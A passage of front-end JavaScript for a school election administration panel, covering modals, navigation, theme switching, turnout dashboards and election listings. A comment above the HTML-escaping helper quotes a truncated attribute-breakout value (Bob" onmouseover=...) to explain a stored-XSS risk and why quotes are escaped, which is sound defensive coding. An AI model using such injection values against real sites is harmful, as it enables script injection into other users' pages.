    info: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><line x1="12" y1="16" x2="12" y2="11"/><circle cx="12" cy="7.5" r=".5" fill="currentColor" stroke="none"/></svg>',
    warning: '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="3" stroke-linecap="round" stroke-linejoin="round"><path d="M12 9v4"/><circle cx="12" cy="16.5" r=".5" fill="currentColor" stroke="none"/><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/></svg>',
};

function showToast(message, type = 'info', { duration = 4500, actionLabel = null, onAction = null } = {}){
    const el = document.createElement('div');
    el.className = `toast ${type}`;
    el.innerHTML = `
        <span class="toast-icon">${TOAST_ICONS[type] || TOAST_ICONS.info}</span>
        <span class="toast-msg">${escapeHtml(message)}${actionLabel ? `<br><button type="button" class="toast-action">${escapeHtml(actionLabel)}</button>` : ''}</span>
        <button type="button" class="toast-close" aria-label="Dismiss">✕</button>
    `;
    const remove = () => {
        el.classList.add('leaving');
        setTimeout(() => el.remove(), 200);
    };
    el.querySelector('.toast-close').addEventListener('click', remove);
    if (actionLabel && onAction) {
        el.querySelector('.toast-action').addEventListener('click', () => { onAction(); remove(); });
    }
    toastStack.appendChild(el);
    if (duration) setTimeout(remove, duration);
    return el;
}

// Promise-based replacement for confirm(). Resolves true/false depending
// on which button the admin clicks.
function showConfirmModal({ title, message, confirmLabel = 'Confirm', cancelLabel = 'Cancel', discardLabel = '', danger = true, returnFocus = null } = {}){
    return new Promise(resolve => {
        const overlay = document.createElement('div');
        const _returnFocus = returnFocus || document.activeElement;
        const hasDiscard = discardLabel !== '';
        overlay.className = 'modal-overlay';
        overlay.innerHTML = `
            <div class="modal-box" role="alertdialog" aria-modal="true" aria-labelledby="confirmModalTitle" aria-describedby="confirmModalMessage">
                <div class="modal-icon ${danger ? 'danger' : 'neutral'}">
                    ${danger
                        ? '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M10.29 3.86L1.82 18a2 2 0 0 0 1.71 3h16.94a2 2 0 0 0 1.71-3L13.71 3.86a2 2 0 0 0-3.42 0z"/><line x1="12" y1="9" x2="12" y2="13"/><line x1="12" y1="17" x2="12.01" y2="17"/></svg>'
                        : '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="10"/><line x1="12" y1="16" x2="12" y2="12"/><line x1="12" y1="8" x2="12.01" y2="8"/></svg>'}
                </div>
                <h3 id="confirmModalTitle">${escapeHtml(title || 'Are you sure?')}</h3>
                <p id="confirmModalMessage">${escapeHtml(message || '')}</p>
                <div class="modal-actions">
                    ${hasDiscard
                        ? `<button type="button" class="btn btn-primary" data-choice="save">${escapeHtml(confirmLabel)}</button><button type="button" class="btn btn-danger" data-choice="discard">${escapeHtml(discardLabel)}</button><button type="button" class="btn btn-secondary" data-choice="cancel">${escapeHtml(cancelLabel)}</button>`
                        : `<button type="button" class="btn btn-secondary" data-choice="cancel">${escapeHtml(cancelLabel)}</button><button type="button" class="btn ${danger ? 'btn-danger' : 'btn-primary'}" data-choice="confirm">${escapeHtml(confirmLabel)}</button>`}
                </div>
            </div>
        `;
        function finish(result){
            if (!overlay.isConnected) return;
            overlay.remove();
            document.removeEventListener('keydown', onKey);
            if (_returnFocus?.isConnected) _returnFocus.focus();
            resolve(result);
        }
        function onKey(e){
            if (e.key === 'Escape') { e.preventDefault(); finish(false); return; }
            if (e.key !== 'Tab') return;
            const focusable = [...overlay.querySelectorAll('button:not([disabled]), [href], input:not([disabled]), select:not([disabled]), textarea:not([disabled]), [tabindex]:not([tabindex="-1"])')];
            const first = focusable[0];
            const last = focusable[focusable.length - 1];
            if (e.shiftKey && document.activeElement === first) { e.preventDefault(); last.focus(); }
            else if (!e.shiftKey && document.activeElement === last) { e.preventDefault(); first.focus(); }
        }
        overlay.addEventListener('click', e => { if (e.target === overlay) finish(false); });
        overlay.querySelector('[data-choice="cancel"]').addEventListener('click', () => finish(false));
        if (hasDiscard) {
            overlay.querySelector('[data-choice="save"]').addEventListener('click', () => finish('save'));
            overlay.querySelector('[data-choice="discard"]').addEventListener('click', () => finish('discard'));
        } else {
            overlay.querySelector('[data-choice="confirm"]').addEventListener('click', () => finish(true));
        }
        document.addEventListener('keydown', onKey);
        document.body.appendChild(overlay);
        overlay.querySelector(`[data-choice="${hasDiscard ? 'cancel' : 'confirm'}"]`).focus();
    });
}

function showElectionExitModal(){
    return showConfirmModal({
        title: 'Save your election day draft?',
        message: 'Save this setup, including incomplete schedules and ballots, or leave without keeping the changes.',
        confirmLabel: 'Save as draft',
        discardLabel: 'Discard changes',
        cancelLabel: 'Keep editing',
        danger: false
    });
}

// ------------------------------------------------------------------
// SIDEBAR / NAV
// ------------------------------------------------------------------
const panelTitles = {dashboard:'Overview', election:'Elections', students:'Students', results:'Results & Reports', logs:'Logs & Activity', settings:'Settings'};
async function showPanel(name, focusId){
    if (wizardIsDirty() || electionSetupIsDirty()) {
        if (electionSetupDraft || wizardMode === 'setup') {
            const choice = await showElectionExitModal();
            if (!choice || choice === 'keep') return false;
            if (choice === 'save' && !(await saveElectionDayDraft())) return false;
        } else if (!(await showConfirmModal({
            title: 'Discard unsaved changes?',
            message: 'You have unsaved election setup changes. Leaving now will discard them.',
            confirmLabel: 'Discard & Leave',
            danger: true,
        }))) {
            return false;
        }
    }
    wizardDraft = null;
    wizardOriginalSnapshot = null;
    electionSetupDraft = null;
    electionSetupOriginalSnapshot = null;
    document.querySelectorAll('.panel').forEach(p => p.classList.remove('active'));
    const activePanel = document.getElementById('panel-' + name);
    activePanel.classList.add('active');
    activePanel.scrollTop = 0;
    document.querySelectorAll('.nav-link').forEach(a => {
        a.classList.remove('active');
        a.removeAttribute('aria-current');
    });
    const activeLink = document.querySelector('.nav-link[data-panel="' + name + '"]');
    activeLink.classList.add('active');
    activeLink.setAttribute('aria-current', 'page');
    document.getElementById('pageHeaderTitle').textContent = panelTitles[name] || 'Operations desk';
    if (name === 'dashboard') renderDashboard();
    if (name === 'election') loadElectionList();
    if (name === 'students') renderStudentList(true);
    if (name === 'results') renderResults(focusId);
    if (name === 'logs') renderLogs();
    if (name === 'settings') renderSettings();
    toggleSidebar(false);
    return true;
}

const hamburger = document.getElementById('hamburgerBtn');
const sidebarEl = document.getElementById('sidebar');
const overlayEl = document.getElementById('sidebarOverlay');
function toggleSidebar(open){
    if (open === undefined) open = !sidebarEl.classList.contains('open');
    sidebarEl.classList.toggle('open', open);
    overlayEl.classList.toggle('active', open);
    hamburger.setAttribute('aria-expanded', String(open));
}
hamburger.addEventListener('click', () => toggleSidebar());
overlayEl.addEventListener('click', () => toggleSidebar(false));
document.addEventListener('keydown', e => {
    if (e.key === 'Escape' && sidebarEl.classList.contains('open')) {
        toggleSidebar(false);
        hamburger.focus();
    }
});
window.addEventListener('resize', () => { if (window.innerWidth > 1180) toggleSidebar(false); });

// ------------------------------------------------------------------
// THEME SWITCHER (dark / light)
// The actual theme was already applied synchronously in <head> (see the
// inline script right after the stylesheet) to avoid a flash of the
// wrong theme on load. This just wires up the toggle button to reflect
// and change that state, and persists the choice for next visit.
//
// Label + icon describe whichever mode is CURRENTLY ACTIVE ("Light Mode"
// while in light mode, "Dark Mode" while in dark mode) — not the action
// clicking it would perform. The switch position (gray+left = off/light,
// green+right = on/dark) tracks the same state in parallel.
// ------------------------------------------------------------------
const THEME_ICON_MOON = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M21 12.79A9 9 0 1 1 11.21 3 7 7 0 0 0 21 12.79Z"/></svg>';
const THEME_ICON_SUN = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="4"/><path d="M12 2v2M12 20v2M4.93 4.93l1.41 1.41M17.66 17.66l1.41 1.41M2 12h2M20 12h2M6.34 17.66l-1.41 1.41M19.07 4.93l-1.41 1.41"/></svg>';
const themeToggleBtn = document.getElementById('themeToggleBtn');
const themeIcon = document.getElementById('themeIcon');
const themeLabelText = document.getElementById('themeLabelText');

function applyThemeUI(theme){
    const isDark = theme === 'dark';
    themeToggleBtn.setAttribute('aria-checked', String(isDark));
    themeIcon.innerHTML = isDark ? THEME_ICON_MOON : THEME_ICON_SUN;
    themeLabelText.textContent = isDark ? 'Light mode' : 'Dark mode';
    themeToggleBtn.setAttribute('aria-label', isDark ? 'Switch to light mode' : 'Switch to dark mode');
}

function setTheme(theme){
    document.documentElement.setAttribute('data-theme', theme);
    localStorage.setItem('adminTheme', theme);
    applyThemeUI(theme);
    updateResultsChartsTheme();
}

themeToggleBtn.addEventListener('click', () => {
    const current = document.documentElement.getAttribute('data-theme') === 'dark' ? 'dark' : 'light';
    setTheme(current === 'dark' ? 'light' : 'dark');
});

// Reflect whatever the early inline script already applied (it set the
// attribute before this script even loaded).
applyThemeUI(document.documentElement.getAttribute('data-theme') === 'dark' ? 'dark' : 'light');

document.getElementById('pageHeaderDate').textContent = new Date().toLocaleDateString('en-US', {weekday:'long', year:'numeric', month:'long', day:'numeric'});

// ------------------------------------------------------------------
// HELPERS
// ------------------------------------------------------------------
// Quote-safe: textContent->innerHTML escapes only & < >, so a
// value like  Bob" onmouseover="...  breaks out of a double-quoted
// HTML attribute (stored XSS — roster fields can come from admin
// forms or imported spreadsheets). Escape quotes too.
function escapeHtml(str){
    return String(str ?? '').replace(/[&<>"']/g, c => ({'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]));
}
function metricCard({label, value, detail, percent = null, ratioLabel = ''}){
    const numericPercent = percent === null || percent === undefined || percent === '' ? NaN : Number(percent);
    const boundedPercent = Number.isFinite(numericPercent) ? Math.round(Math.max(0, Math.min(100, numericPercent)) * 10) / 10 : null;
    return `<article class="metric-card">
        <div class="metric-card-top"><h3>${escapeHtml(label)}</h3></div>
        <strong class="metric-card-value">${escapeHtml(value)}</strong>
        <p class="metric-card-detail">${escapeHtml(detail)}</p>
        ${boundedPercent === null ? '' : `<div class="metric-card-meter" aria-hidden="true"><span style="width:${boundedPercent}%;"></span></div>
        <div class="metric-card-foot"><span>${escapeHtml(ratioLabel || 'Share')}</span><strong>${boundedPercent}%</strong></div>`}
    </article>`;
}
// Server-generated timestamps (activity_logs.created_at, via Postgres's
// CURRENT_TIMESTAMP) are stored in UTC, unlike election start/end dates
// which are literal wall-clock values the admin typed in and are never
// converted. Without the explicit "Z", `new Date("2026-08-12 05:05:23")`
// gets parsed as if 05:05 were already the browser's local time — so a
// log written at 05:05 UTC (1:05 PM in a UTC+8 timezone like the
// Philippines) would incorrectly display as "5:05 AM" instead of
// converting to the viewer's actual local time. Appending "Z" tells the
// parser the value is UTC, so toLocaleString()/toLocaleDateString()
// below correctly convert it to whatever timezone the browser is in.
function parseServerTimestamp(str){
    return new Date(str.replace(' ', 'T') + 'Z');
}
function fmtDateTime(value){
    if (!value) return '—';
    const d = value instanceof Date ? value : new Date(value);
    if (Number.isNaN(d.getTime())) return '—';
    return `${formatDisplayDate(value)}, ${d.toLocaleTimeString('en-US', {hour:'numeric', minute:'2-digit'})}`;
}
function fmtDateOnly(value){
    return formatDisplayDate(value);
}
function fmtTimeOnly(value){
    if (!/^([01]\d|2[0-3]):[0-5]\d$/.test(value || '')) return '—';
    const [hour, minute] = value.split(':').map(Number);
    return `${hour % 12 || 12}:${String(minute).padStart(2, '0')} ${hour >= 12 ? 'PM' : 'AM'}`;
}
function electionStatusGroup(status){
    if (status === 'upcoming') return 'scheduled';
    if (status === 'ended') return 'closed';
    return status === 'paused' || status === 'archived' ? 'closed' : status;
}
function statusLabel(s){
    return {draft:'Draft', scheduled:'Upcoming', ongoing:'Ongoing', closed:'Ended'}[electionStatusGroup(s)] || s;
}
function statusClass(s){
    return {draft:'draft', scheduled:'scheduled', ongoing:'', closed:'closed'}[electionStatusGroup(s)] || '';
}
// Consistent school-year badge used on election cards and results.
function syBadgeHtml(label){
    if (!label) return '';
    return `<span class="sy-badge" title="School year these officers serve">SY ${escapeHtml(label)}</span>`;
}
// Fire-and-forget: post an activity line to the real activity_logs table.
// Never awaited by callers and never throws — a logging hiccup should
// never block or fail the actual action that triggered it.
function addLog(text){
    fetch(LOGS_API, {
        method: 'POST',
        headers: {'Content-Type': 'application/json'},
        body: JSON.stringify({csrf_token: CSRF_TOKEN, action: text}),
    }).catch(() => {});
}
function formatActivityDates(value){
    const monthNumbers = {jan:1, feb:2, mar:3, apr:4, may:5, jun:6, jul:7, aug:8, sep:9, oct:10, nov:11, dec:12};
    return String(value ?? '')
        .replace(/\b(\d{4})-(\d{2})-(\d{2})\b/g, date => formatDisplayDate(date))
        .replace(/\b(\d{1,2})\/(\d{1,2})\/(\d{4})\b/g, (_, month, day, year) => formatDisplayDate(`${year}-${month.padStart(2, '0')}-${day.padStart(2, '0')}`))
        .replace(/\b(Jan(?:uary)?|Feb(?:ruary)?|Mar(?:ch)?|Apr(?:il)?|May|Jun(?:e)?|Jul(?:y)?|Aug(?:ust)?|Sep(?:t(?:ember)?)?|Oct(?:ober)?|Nov(?:ember)?|Dec(?:ember)?)\s+(\d{1,2}),\s+(\d{4})\b/gi, (_, month, day, year) => formatDisplayDate(`${year}-${String(monthNumbers[month.slice(0, 3).toLowerCase()]).padStart(2, '0')}-${day.padStart(2, '0')}`));
}
function logLine(l){
    return `<div class="log-item"><span class="log-dot"></span><time class="log-time" datetime="${escapeHtml(l.created_at)}">${escapeHtml(logTimeOnly(l.created_at))}</time><span class="log-text">${l.admin_username ? `<strong>${escapeHtml(l.admin_username)}</strong><span>Administrator</span>` : '<strong>System</strong><span>Automated event</span>'}${escapeHtml(formatActivityDates(l.action))}</span></div>`;
}
// ------------------------------------------------------------------
// DASHBOARD PANEL (real data from API)
// ------------------------------------------------------------------
async function renderDashboard(){
    document.getElementById('panel-dashboard').innerHTML = `
        <div class="overview-main">
            <div class="ops-ledger overview-metrics">${'<div class="skeleton skel-stat-box"></div>'.repeat(4)}</div>
            <section class="turnout-panel overview-participation"><div class="skeleton skel-line w60" style="height:120px;"></div></section>
        </div>
        <div class="ops-grid"><div class="skeleton skel-card" style="height:320px;"></div><div class="skeleton skel-card" style="height:320px;"></div></div>
    `;
    try {
        const res = await fetch(ELECTIONS_API);
        const elections = await res.json();
        currentElections = elections; // keep the shared global in sync so eligibleElectionsForStudent()/voteStatusForStudent() below (and anywhere else) see the current election list
        const totalElections = elections.length;
        const active = elections.filter(e => e.status === 'ongoing').length;
        const closed = elections.filter(e => electionStatusGroup(e.status) === 'closed').length;
        const scheduled = elections.filter(e => ['draft', 'scheduled'].includes(electionStatusGroup(e.status))).length;

        const students = await fetchStudents(true); // dashboard always shows the freshest numbers
        const totalStudents = students.length;
        // Every denominator on this dashboard uses the same "eligible
        // voter" definition as results.php and electionTurnout(): an
        // active account that isn't dropped or graduated.
        const eligibleStudents = students.filter(isEligibleVoter);
        const eligibleVoters = eligibleStudents.length;

        // "Voted" means the student submitted a ballot (possibly empty) in
        // at least one election they're eligible for. voted_election_ids
        // comes from ballot_submissions, so this matches what the student
        // dashboard and results page report.
        let voted = 0;
        eligibleStudents.forEach(s => {
            const st = voteStatusForStudent(s, '');
            if (st.votedCount > 0) voted++;
        });
        const notVoted = Math.max(eligibleVoters - voted, 0);
        const pct = eligibleVoters ? Math.round((voted/eligibleVoters)*100) : 0;
        const eligiblePct = totalStudents ? Math.round((eligibleVoters / totalStudents) * 100) : null;
        const pendingPct = eligibleVoters ? Math.round((notVoted / eligibleVoters) * 100) : null;
        const openPct = totalElections ? Math.round((active / totalElections) * 100) : null;
        const participationSummary = eligibleVoters
            ? `${voted} of ${eligibleVoters} eligible students submitted a ballot; ${notVoted} ${notVoted === 1 ? 'is' : 'are'} still pending.`
            : 'No eligible voters are registered yet.';

        const logsRes = await fetch(`${LOGS_API}?limit=5`);
        const logs = logsRes.ok ? await logsRes.json() : [];

        const deptMap = {};
        eligibleStudents.forEach(s => {
            const d = s.department || 'Unknown';
            if (!deptMap[d]) deptMap[d] = {total:0, voted:0};
            deptMap[d].total++;
            const st = voteStatusForStudent(s, '');
            if (st.votedCount > 0) deptMap[d].voted++;
        });
        const deptRows = Object.keys(deptMap).sort().map((d, index) => {
            const info = deptMap[d];
            const p = info.total ? Math.round((info.voted/info.total)*100) : 0;
            return `
            <div class="dept-row">
                <span class="dept-index">${String(index + 1).padStart(2, '0')}</span>
                <div class="dept-name" title="${escapeHtml(d)}">${escapeHtml(d)}</div>
                <div class="dept-bar"><div class="progress-bar-track"><div class="progress-bar-fill" style="width:${p}%;"></div></div></div>
                <div class="dept-nums">${info.voted}/${info.total} (${p}%)</div>
            </div>`;
        }).join('');

        const r = 54, circ = 2 * Math.PI * r;
        const votedLen = circ * (pct/100);
        const donut = `
        <svg width="150" height="150" viewBox="0 0 150 150" aria-hidden="true">
            <circle cx="75" cy="75" r="${r}" fill="none" style="stroke:var(--line);" stroke-width="16"></circle>
            <circle cx="75" cy="75" r="${r}" fill="none" stroke="var(--brand-green-accent)" stroke-width="16"
                stroke-dasharray="${votedLen} ${circ - votedLen}" stroke-linecap="round"
                transform="rotate(-90 75 75)"></circle>
            <text x="75" y="70" text-anchor="middle" font-size="26" font-weight="700" style="fill:var(--ink);">${pct}%</text>
            <text x="75" y="90" text-anchor="middle" font-size="11" style="fill:var(--muted);">participation</text>
        </svg>`;

        // Turnout trend — best-effort only. This is NOT server-side history;
        // it's a small log of turnout snapshots kept in THIS browser's
        // localStorage, recorded at most once every 5 minutes the dashboard
        // is viewed. It resets if the admin switches browsers/devices or
        // clears site data. A real cross-device trend would need a
        // server-side snapshots table — flagging that rather than pretending
        // this is more durable than it is.
        let turnoutHistory = [];
        try { turnoutHistory = JSON.parse(localStorage.getItem('turnoutHistory') || '[]'); } catch(e) { turnoutHistory = []; }
        const lastSnap = turnoutHistory[turnoutHistory.length - 1];
        if (!lastSnap || Date.now() - lastSnap.t > 5 * 60 * 1000) {
            turnoutHistory.push({t: Date.now(), pct});
            if (turnoutHistory.length > 20) turnoutHistory = turnoutHistory.slice(-20);
            try { localStorage.setItem('turnoutHistory', JSON.stringify(turnoutHistory)); } catch(e) {}
        }
        // Compares against the PREVIOUS snapshot (index length-2, i.e. the
        // one right before this one), not the oldest one in the rolling
        // 20-entry window — "since your last check" should mean since the
        // last time you looked, not since whenever this window happened
        // to start (which could've been over an hour of checks ago).
        const trendDelta = turnoutHistory.length > 1 ? pct - turnoutHistory[turnoutHistory.length - 2].pct : null;

        const logsPreview = logs.slice(0,5).map(logLine).join('');

        const recentElections = elections.slice(0,4).map((e, index) => `
            <div class="board-row">
                <span class="board-index">${String(index + 1).padStart(2, '0')}</span>
                <div class="board-name">
                    <strong>${escapeHtml(e.name)}</strong>
                    <span>${e.type === 'SSG' ? 'School-wide election' : escapeHtml(e.department || 'Faculty election')}</span>
                </div>
                <span class="status-large ${statusClass(e.status)}"><span class="status-dot"></span>${statusLabel(e.status)}</span>
                <button class="btn btn-secondary btn-sm" onclick="viewElectionResults(${e.id})">View</button>
            </div>
        `).join('');

        const gettingStarted = (totalStudents === 0 && totalElections === 0) ? `
            <section class="setup-banner">
                <div>
                    <span class="eyebrow">First run</span>
                    <h2>Build the election register.</h2>
                    <p>Use Students to add or import the voter roll, then use Elections to configure the shared election day.</p>
                </div>
            </section>` : '';

        document.getElementById('panel-dashboard').innerHTML = `
            ${gettingStarted}
            <div class="overview-main">
                <div class="ops-ledger overview-metrics" aria-label="Election operations summary">
                    ${metricCard({label:'Eligible voters', value:eligibleVoters, detail:`${eligibleVoters} of ${totalStudents} registered accounts · ${eligiblePct ?? 0}% eligible`, percent:eligiblePct, ratioLabel:'Eligible'})}
                    ${metricCard({label:'Ballots submitted', value:voted, detail:participationSummary, percent:eligibleVoters ? pct : null, ratioLabel:'Submitted'})}
                    ${metricCard({label:'Yet to vote', value:notVoted, detail:`Eligible voters without a ballot · ${pendingPct ?? 0}% still pending`, percent:pendingPct, ratioLabel:'Pending'})}
                    ${metricCard({label:'Open now', value:active, detail:`${scheduled} upcoming or in draft · ${closed} ended`, percent:openPct, ratioLabel:'Accepting ballots'})}
                </div>
                <section class="turnout-panel overview-participation" aria-labelledby="participationTitle">
                    <div class="turnout-kicker"><h2 id="participationTitle">Distinct participation</h2><strong>${voted} of ${eligibleVoters}</strong></div>
                    <div class="donut-wrap">
                        ${donut}
                        <div class="donut-legend">
                            <div class="lg-item"><span class="dot" style="background:var(--brand-green-accent);"></span>Ballot submitted — ${voted}</div>
                            <div class="lg-item"><span class="dot" style="background:var(--line-strong);"></span>Yet to vote — ${notVoted}</div>
                        </div>
                    </div>
                    <div class="participation-footer">
                        <p class="trend-note">${trendDelta === null ? 'Tracking checks on this device' : (trendDelta === 0 ? 'No change since your last check' : `<strong>${trendDelta > 0 ? '▲' : '▼'} ${Math.abs(trendDelta)} pt${Math.abs(trendDelta)===1?'':'s'}</strong> since your last check`)} <em>(this device only)</em></p>
                    </div>
                </section>
            </div>
            <div class="ops-grid">
                <section class="ops-panel faculty-panel" aria-labelledby="facultyTurnoutTitle">
                    <div class="ops-panel-head">
                        <div><span class="eyebrow">Participation</span><h2 id="facultyTurnoutTitle">Turnout by faculty</h2></div>
                    </div>
                    <div class="dept-ledger">${deptRows || '<div class="empty-ledger">No eligible students are registered yet.</div>'}</div>
                </section>
                <div class="ops-side-stack">
                    <section class="ops-panel recent-elections" aria-labelledby="recentElectionsTitle">
                        <div class="ops-panel-head">
                            <div><span class="eyebrow">Contests</span><h2 id="recentElectionsTitle">Recent elections</h2></div>
                        </div>
                        <div class="board-list">${recentElections || '<div class="empty-ledger">No elections are on the register yet.</div>'}</div>
                    </section>
                    <section class="ops-panel" aria-labelledby="activityTitle">
                        <div class="ops-panel-head">
                            <div><span class="eyebrow">Audit</span><h2 id="activityTitle">Latest activity</h2></div>
                        </div>
                        <div class="activity-ledger">${logsPreview || '<div class="empty-ledger">No administrative activity has been recorded yet.</div>'}</div>
                    </section>
                </div>
            </div>
        `;
    } catch (e) {
        document.getElementById('panel-dashboard').innerHTML = '<div class="alert alert-error">Could not load dashboard data.</div>';
    }
}

// ------------------------------------------------------------------
// ELECTION LIST + WIZARD (fully DB-backed)
// ------------------------------------------------------------------
let currentElections = [];
let electionDayDrafts = [];
let electionStatusFilter = 'all';
let electionSchoolYearFilter = 'all';
const ELECTION_STATUS_ORDER = ['draft', 'ongoing', 'scheduled', 'closed'];
const ELECTION_STATUS_GROUP_LABEL = {ongoing:'Live now', scheduled:'Upcoming', draft:'Drafts', closed:'Ended'};
let wizardDraft = null;
let wizardOriginalSnapshot = null;
let wizardMode = 'edit';
let setupEditingKey = null;
let electionSetupDraft = null;
let electionSetupOriginalSnapshot = null;
let electionSetupRequestId = 0;
let electionDayStarting = false;
let electionDaySaving = false;
let electionDetailsCache = {};
let electionCloneOpen = false;
let electionCloneMode = 'school-year';
let electionCloneSourceId = '';
let electionCloneOptions = {name: false, positions: true, candidates: false};
let electionCloneApplying = false;
let electionCloneApplyingDraft = null;

// True once anything in the wizard has actually changed from where it
// started (a blank draft, or the election as loaded for editing).
function wizardIsDirty(){
    if (!wizardDraft) return false;
    return JSON.stringify(wizardDraft) !== wizardOriginalSnapshot;
}
function electionSetupIsDirty(){
    if (!electionSetupDraft) return false;
    return JSON.stringify(electionSetupDraft) !== electionSetupOriginalSnapshot;
}
let wizardStep = 1;
let wizardInvalidFields = new Set(); // field keys currently showing an inline validation error (see goToCandidates)
// Faculty (departments table) / School Year / Year Level are all
// admin-editable via the Settings panel (api/settings.php) — populated
// from the server instead of a fixed list. Year level is no longer
// picked directly anywhere in this UI: it's computed from a student's
// School Year vs. the active one (see computeYearLevelClient() below,
// mirroring computeYearLevel() in includes/functions.php).
// loadSettingsData() fills these in during init(), before any panel that
// depends on them renders.
let departmentOptions = []; // Faculty codes — variable name kept as-is to avoid touching every call site
let yearOptions = [];
let schoolYearOptions = []; // [{id, label, start_year, is_active, sort_order}, ...]
let activeSchoolYear = null; // the one row from schoolYearOptions with is_active true, or null
let settingsData = { departments: [], programs: [], year_levels: [], school_years: [] };
let departmentAddOpen = false;
let programAddOpen = false;
let departmentEditKey = null;
let departmentSaving = new Set();
let programEditId = null;
let programSavingId = null;

// ------------------------------------------------------------------
// ELECTION LOGOS (SSG site-wide logo + per-department DSG logos)
// Populated by loadSettingsData() below, from the same GET /api/settings.php
// response that already feeds departmentOptions/yearOptions/schoolYearOptions.
// ------------------------------------------------------------------
let ssgLogo = null;          // base64 data URL, or null if not uploaded yet
let departmentLogos = {};    // { department_code: base64 data URL or null }

// Generic "institution" glyph — same one includes/functions.php renders
// server-side (defaultElectionLogoSvg()) — shown whenever SSG or a
// department doesn't have a logo uploaded yet, instead of a broken image
// or an emoji.
const ELOGO_PLACEHOLDER_SVG = '<svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" class="elogo-placeholder"><path d="M3 21h18"/><path d="M5 21V9.5L12 4l7 5.5V21"/><path d="M9 21v-6h6v6"/></svg>';

function electionLogoHtml(type, departmentCode){
    const logo = type === 'SSG' ? ssgLogo : (departmentLogos[departmentCode] || null);
    if (logo) return `<img src="${escapeHtml(logo)}" alt="" class="elogo-img">`;
    return ELOGO_PLACEHOLDER_SVG;
}

async function loadSettingsData(force = false){
    if (!force && (settingsData.departments.length || settingsData.year_levels.length)) return;
    try {
        const res = await fetch(SETTINGS_API);
        settingsData = await res.json();
    } catch (e) {
        settingsData = { departments: [], programs: [], year_levels: [], school_years: [], site_settings: {} };
    }
    departmentOptions = settingsData.departments.map(d => d.code);
    yearOptions = settingsData.year_levels.map(y => y.name);
    schoolYearOptions = settingsData.school_years || [];
    activeSchoolYear = schoolYearOptions.find(sy => sy.is_active) || null;
    ssgLogo = (settingsData.site_settings && settingsData.site_settings.ssg_logo) || null;
    departmentLogos = {};
    settingsData.departments.forEach(d => { departmentLogos[d.code] = d.logo || null; });
}

// Client-side mirror of currentSchoolYearStartYear() in includes/functions.php.
function currentSchoolYearStartYearClient(){
    return new Date().getFullYear();
}

// Client-side mirror of computeYearLevel() in includes/functions.php —
// used so the Students panel can show a student's year level live as the
// admin picks a School Year, without a round trip. Source of truth is
// still whatever the server actually stored (and login.php refreshes it
// on every login regardless).
function computeYearLevelClient(studentStartYear){
    if (!studentStartYear) return { index: null, label: null, blocked: false };
    const index = (currentSchoolYearStartYearClient() - studentStartYear) + 1;
    const label = yearOptions[Math.max(index, 1) - 1] || null;
    return { index, label, blocked: index >= 5 };
}

async function loadElectionList(){
    document.getElementById('panel-election').innerHTML = `
        <div class="panel-flex-header"><div class="skeleton skel-line w40" style="height:24px;width:180px;"></div></div>
        ${'<div class="skeleton skel-card"></div>'.repeat(2)}
    `;
    try {
        const [electionsResponse, draftsResponse] = await Promise.all([
            fetch(ELECTIONS_API),
            fetch(`${ELECTIONS_API}?drafts=1`)
        ]);
        const [elections, drafts] = await Promise.all([electionsResponse.json(), draftsResponse.json()]);
        if (!electionsResponse.ok || !draftsResponse.ok || !Array.isArray(elections) || !Array.isArray(drafts)) {
            throw new Error('Election register response was invalid.');
        }
        currentElections = elections;
        electionDayDrafts = drafts;
        renderElectionList();
    } catch (e) {
        document.getElementById('panel-election').innerHTML = '<div class="alert alert-error">Failed to load elections.</div>';
    }
}

const ELECTION_STATUS_DOT_COLOR = {ongoing:'var(--success)', scheduled:'#f59e0b', draft:'var(--muted)', closed:'var(--danger)'};

function renderElectionCard(e){
    const lifecycle = electionStatusGroup(e.status);
    const now = new Date();
    const end = new Date(e.end_date);
    let remainingHtml;
    if (lifecycle === 'ongoing') {
        const diff = Math.max(end - now, 0);
        const h = Math.floor(diff/3600000), m = Math.floor((diff%3600000)/60000), s = Math.floor((diff%60000)/1000);
        remainingHtml = `<div class="remaining-time"><strong>Voting closes in</strong><span>${String(h).padStart(2,'0')}:${String(m).padStart(2,'0')}:${String(s).padStart(2,'0')}</span></div>`;
    } else if (lifecycle === 'closed') {
        remainingHtml = '<div class="remaining-time">Voting has ended.</div>';
    } else if (lifecycle === 'draft') {
        remainingHtml = '<div class="remaining-time">Draft ballot · ready to add to an election day</div>';
    } else {
        remainingHtml = `<div class="remaining-time">Scheduled for ${fmtDateOnly(e.start_date)}</div>`;
    }

    const canEdit = lifecycle !== 'ongoing' && lifecycle !== 'closed' && lifecycle !== 'scheduled' && e.status !== 'paused';
    const canDelete = lifecycle !== 'ongoing' && lifecycle !== 'closed' && lifecycle !== 'scheduled' && e.status !== 'paused';
    const primaryActions = `<button class="btn btn-secondary btn-sm" onclick="viewElectionResults(${e.id})">View results</button>`;
    const secondaryActions = `
        ${canEdit ? `<button class="btn btn-secondary btn-sm" onclick="editElection(${e.id})">${lifecycle === 'draft' ? 'Edit draft' : 'Edit details'}</button>` : ''}
        ${lifecycle === 'draft' ? `<button class="btn btn-secondary btn-sm" onclick="addDraftToSetup(${e.id})">Add to election day</button>` : ''}
        ${canDelete ? `<button class="btn btn-danger btn-sm" onclick="deleteElection(${e.id})">Delete</button>` : ''}
    `;

    return `
    <article class="election-card election-record status-${lifecycle}">
        <div class="record-main">
            <div class="record-identity">
                <div class="election-logo-badge">${electionLogoHtml(e.type, e.department)}</div>
                <div>
                    <h2 class="election-title">${escapeHtml(e.name)}</h2>
